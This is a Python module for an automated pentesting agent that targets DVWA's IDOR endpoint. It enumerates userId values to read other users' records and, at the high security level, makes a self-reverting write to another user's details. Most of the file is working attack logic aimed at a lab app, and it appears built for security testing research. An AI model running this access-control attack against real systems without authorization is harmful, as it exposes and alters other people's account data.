"""Access Control IDOR agent with real HTTP execution."""

from __future__ import annotations

import logging
import json
import re
from typing import Any

from agents.agent_telemetry import exploit_event, probe_event, score_event
from foundation.http_client import http_accounted
from agents.state_utils import (
    agent_visit_gate,
    candidate_payloads_for_stage,
    chain_check as _chain_check,
    graph_visit,
    make_update,
    merge_probe_observations,
    normalize_security_level,
    previously_executed_exploit_payloads,
    probe_outcome_update,
    probe_stage_blocked_update,
    resolve_stage_control_payloads,
    visit_block_update,
)
from foundation.control_catalog import quarantine_update
from core.state import ExploitationState, MODULE_TO_KG_NODE
from foundation.session_manager import DVWASession, session_fingerprint
from foundation.verifier import (
    CHANGE_USER_DETAILS_PATH,
    SYNTHETIC_NONADMIN_USERS,
    Verifier,
    execute_self_reverting_user_details_check,
)
from agents.access_control.session import open_access_control_session, permission_evidence_fields, user_object_id

logger = logging.getLogger(__name__)

AGENT_ID = "ac_idor"
MODULE_PATH = "/vulnerabilities/authbypass/get_user_data.php"
_PROBE_OBSERVATION_KEY = "object_ids_enumerable"

# Signals indicating the response contains user-specific data
_DATA_SIGNALS = [
    "admin", "gordonb", "pablo", "smithy",
    "first name", "surname", "user id",
    "password",
]


def _contains_target_record(body: str, user_id: str) -> bool:
    """Require the requested user record, rather than generic page visibility."""
    try:
        decoded = json.loads(body)
    except (TypeError, ValueError):
        decoded = None
    rows = decoded if isinstance(decoded, list) else [decoded] if isinstance(decoded, dict) else []
    for row in rows:
        if not isinstance(row, dict):
            continue
        identifier = next((str(row[key]) for key in ("user_id", "userId", "id") if row.get(key) is not None), None)
        text = " ".join(str(value) for value in row.values()).lower()
        if identifier == str(user_id) and (user_id != "1" or "admin" in text):
            return True
    # Some DVWA fixture variants return the row in HTML rather than JSON.
    if user_id == "1" and re.search(r"(?:user\s*id|user_id|id)\s*[:=\" ]+1\b.{0,160}\badmin\b|\badmin\b.{0,160}(?:user\s*id|user_id|id)\s*[:=\" ]+1\b", body, re.I | re.S):
        return True
    return False


@http_accounted(role="detection_control", method=AGENT_ID)
def _probe_preconditions(
    session: DVWASession, payloads: list[str], already_tried: set[str]
) -> tuple[bool, list[str], dict[str, bool], list[dict]]:
    """Enumerate predictable object IDs to detect IDOR.

    Returns (precondition_met, tried_payloads, observations, telemetry_events).
    """
    observations: dict[str, bool] = {}
    tried: list[str] = []
    events: list[dict] = []
    verifier = Verifier()
    pre_control_fingerprint = session_fingerprint(session)

    sent_any = False
    responses: list[tuple[str, str, int]] = []  # (payload, text, length)
    for payload in payloads:
        if payload in already_tried:
            continue
        candidate_id = getattr(payload, "candidate_id", None)
        sent_any = True
        try:
            test_id = payload.strip()
            if test_id == "1":
                continue
            tried.append(payload)
            resp = session.get(MODULE_PATH, params={"userId": test_id})
            events.append(probe_event(AGENT_ID, f"userId={test_id}", resp.status_code, False,
                endpoint=MODULE_PATH, response=resp,
                control_id=getattr(payload, "control_id", None)))
            events[-1]["payload"].update(permission_evidence_fields(session, session._principal_id,
                session._initial_session_fingerprint, object_id=user_object_id(test_id)))
            events[-1]["payload"]["pre_control_session_fingerprint"] = pre_control_fingerprint
            if resp.status_code == 200:
                responses.append((test_id, resp.text, len(resp.text)))
                records_visible = bool(_parse_records(resp.text))
                if records_visible or verifier.contains_any(resp.text, _DATA_SIGNALS).ok:
                    events[-1]["payload"].update(signal_detected=True, verified_grade=1,
                        verification_reason="verified_probe_precondition")
                    observations[_PROBE_OBSERVATION_KEY] = True
                    return True, tried, observations, events
        except Exception as exc:
            logger.warning("[%s] PROBE request failed: %s", AGENT_ID, exc)
            events.append(probe_event(AGENT_ID, f"userId={payload}", None, False,
                control_id=getattr(payload, "control_id", None)))

    if not sent_any:
        return False, tried, {}, events
    observations[_PROBE_OBSERVATION_KEY] = False
    return False, tried, observations, events


@http_accounted(phase="method", role="candidate", method=AGENT_ID)
def _attempt_exploit(
    session: DVWASession,
    payloads: list[str],
    already_tried: set[str],
    security_level: str = "low",
) -> tuple[int, list[str], list[str], list[dict]]:
    """Confirm unauthorized data access. Returns (score, tried, confirmed_vulns, events)."""
    tried: list[str] = []
    events: list[dict] = []
    confirmed: list[str] = []
    score = 0
    verifier = Verifier()

    for payload in payloads:
        if payload in already_tried:
            continue
        candidate_id = getattr(payload, "candidate_id", None)
        tried.append(payload)
        try:
            test_id = payload.strip()
            if security_level == "high" and test_id in SYNTHETIC_NONADMIN_USERS:
                resp, write_ok, revert_ok = execute_self_reverting_user_details_check(session, test_id)
                events.append(exploit_event(AGENT_ID, f"userId={test_id}", resp.status_code, write_ok,
                    endpoint=CHANGE_USER_DETAILS_PATH, response=resp, candidate_id=candidate_id))
                events[-1]["payload"].update(permission_evidence_fields(session, session._principal_id,
                    session._initial_session_fingerprint, object_id=user_object_id(test_id),
                    action="write",
                    consumed_source_evidence_id=getattr(session, "_consumed_source_evidence_id", None)))
                events[-1]["payload"]["reverted"] = revert_ok
                if write_ok:
                    events[-1]["payload"].update(signal_detected=True, verified_grade=3,
                        verification_reason="verified_permission_candidate")
                    score = max(score, 3)
                    confirmed.append(MODULE_TO_KG_NODE[AGENT_ID])
                    break
                continue
            resp = session.get(MODULE_PATH, params={"userId": test_id})
            visible = resp.status_code == 200 and _contains_target_record(resp.text, test_id)
            events.append(exploit_event(AGENT_ID, f"userId={test_id}", resp.status_code, visible,
                endpoint=MODULE_PATH, response=resp, candidate_id=candidate_id))
            events[-1]["payload"].update(permission_evidence_fields(session, session._principal_id,
                session._initial_session_fingerprint, object_id=user_object_id(test_id),
                consumed_source_evidence_id=getattr(session, "_consumed_source_evidence_id", None)))
            if visible:
                events[-1]["payload"].update(signal_detected=True, verified_grade=3,
                    verification_reason="verified_permission_candidate")
                score = max(score, 3)
                confirmed.append(MODULE_TO_KG_NODE[AGENT_ID])
                break
        except Exception as exc:
            logger.warning("[%s] EXPLOIT request failed: %s", AGENT_ID, exc)
            events.append(exploit_event(AGENT_ID, f"userId={payload}", None, False,
                candidate_id=candidate_id))

    return score, tried, confirmed, events

def ac_idor_agent(state: ExploitationState) -> dict[str, Any]:
    """Execute the IDOR static method agent for access-control testing.

    Reads validated object-id candidates, discovered endpoints, session
    configuration, existing observations, and tried payload memory. The agent
    probes object-id enumerability, attempts unauthorized object access over
    HTTP, confirms `ac_idor_confirmed` on access evidence, and runs shared
    chain scoring when the method succeeds.

    Args:
        state: Current shared LangGraph state.

    Returns:
        Partial state update for observations, tried payloads, scores,
        confirmed vulnerabilities, achieved outcomes, and telemetry events.
    """
    target_url = state.get("target_url", "")
    security_level = normalize_security_level(state.get("security_level"))

    if not target_url:
        return make_update(state=state, module_name=AGENT_ID, score=0, tried_payloads=[])
    visit_gate = agent_visit_gate(state, AGENT_ID)
    if not visit_gate["allow"]:
        return visit_block_update(state, AGENT_ID, stop=visit_gate["stop"], gate=visit_gate["gate"])

    session = None
    try:
        session, principal, initial_fingerprint, consumed_source_evidence_id = open_access_control_session(
            state, AGENT_ID, security_level)
        session._principal_id = principal
        session._initial_session_fingerprint = initial_fingerprint
        session._consumed_source_evidence_id = consumed_source_evidence_id

        confirmed_vulns: list[str] = []
        achieved_outcomes: list[str] = []
        score = 0
        telemetry_events: list[dict[str, Any]] = []
        all_tried: list[str] = []
        observations: dict[str, bool] = {}

        # Stage 1: PROBE (safe own/invalid object baselines)
        probe_payloads = candidate_payloads_for_stage(state, AGENT_ID, security_level, "probe")
        principal_id = getattr(session, "_principal_id", None) or getattr(session, "_username", None)
        probe_payloads = resolve_stage_control_payloads(state, AGENT_ID, probe_payloads, principal_id)
        if graph_visit(state, AGENT_ID) and not probe_payloads:
            return probe_stage_blocked_update(state, AGENT_ID)
        probe_ok, tried, probe_obs, probe_events = _probe_preconditions(
            session, probe_payloads, set()
        )
        all_tried.extend(tried)
        telemetry_events.extend(probe_events)
        observations.update(probe_obs)
        probe_update, quarantine = probe_outcome_update(
            state, AGENT_ID, observations, probe_events, principal_id=principal_id,
            session_fingerprint=session_fingerprint(session))
        if quarantine:
            blocked = quarantine_update(
                state, method=AGENT_ID, visit_id=state.get("selected_visit_id"),
                control_id=f"{AGENT_ID}:probe:control", control_class="detection",
                reason=quarantine, detail="detection control exceeded its evidence role",
                evidence_refs=[f"control:{AGENT_ID}"],
                snapshot=probe_update.get("probe_controls", {}).get(AGENT_ID))
            blocked.update(visit_block_update(
                state, AGENT_ID, stop="quarantine",
                gate={"reason": quarantine, "evidence_refs": []}))
            blocked["telemetry_events"] = [*telemetry_events, *blocked.get("telemetry_events", [])]
            return blocked
        probe_status = (probe_update.get("precondition_status") or {}).get(_PROBE_OBSERVATION_KEY)
        if probe_status != "true":
            update = make_update(
                state=state, module_name=AGENT_ID, score=0,
                tried_payloads=all_tried, telemetry_events=telemetry_events,
                default_candidate_stop_reason=(
                    "precondition_false" if probe_status == "false" else "precondition_unknown"),
            )
            update.update(probe_update)
            return update

        score = max(score, 1)

        # Stage 2: EXPLOIT (own current-visit candidate requests only)
        all_exploit = candidate_payloads_for_stage(state, AGENT_ID, security_level, "exploit")
        exploit_done = previously_executed_exploit_payloads(
            state, AGENT_ID, state.get("selected_visit_id"))

        exploit_score, tried, confirmed, exploit_events = _attempt_exploit(
            session, all_exploit, exploit_done, security_level=security_level
        )
        all_tried.extend(tried)
        telemetry_events.extend(exploit_events)
        score = max(score, exploit_score)
        confirmed_vulns.extend(confirmed)

        # Stage 3: CHAIN CHECK
        if confirmed_vulns:
            chain_score, chain_achieved = _chain_check(confirmed_vulns[0], state)
            if chain_score >= 4:
                score = max(score, chain_score)
                achieved_outcomes.extend(chain_achieved)

        telemetry_events.append(score_event(AGENT_ID, score, confirmed_vulns, achieved_outcomes))

        update = make_update(
            state=state, module_name=AGENT_ID, score=score,
            tried_payloads=all_tried,
            confirmed_vulns=confirmed_vulns or None,
            achieved_outcomes=achieved_outcomes or None,
            telemetry_events=telemetry_events,
        )
        merge_probe_observations(update, probe_update, state, observations)
        return update
    except Exception as exc:
        logger.warning("[%s] Session or execution failed: %s", AGENT_ID, exc)
        return make_update(
            state=state, module_name=AGENT_ID, score=0, tried_payloads=[],
            failure_agents=[AGENT_ID],
            execution_error=exc,
        )
    finally:
        if session is not None:
            session.close()


def _parse_records(body: str) -> list[dict]:
    try:
        rows = json.loads(body)
    except (TypeError, ValueError):
        return []
    return [row for row in rows if isinstance(row, dict)] if isinstance(rows, list) else []
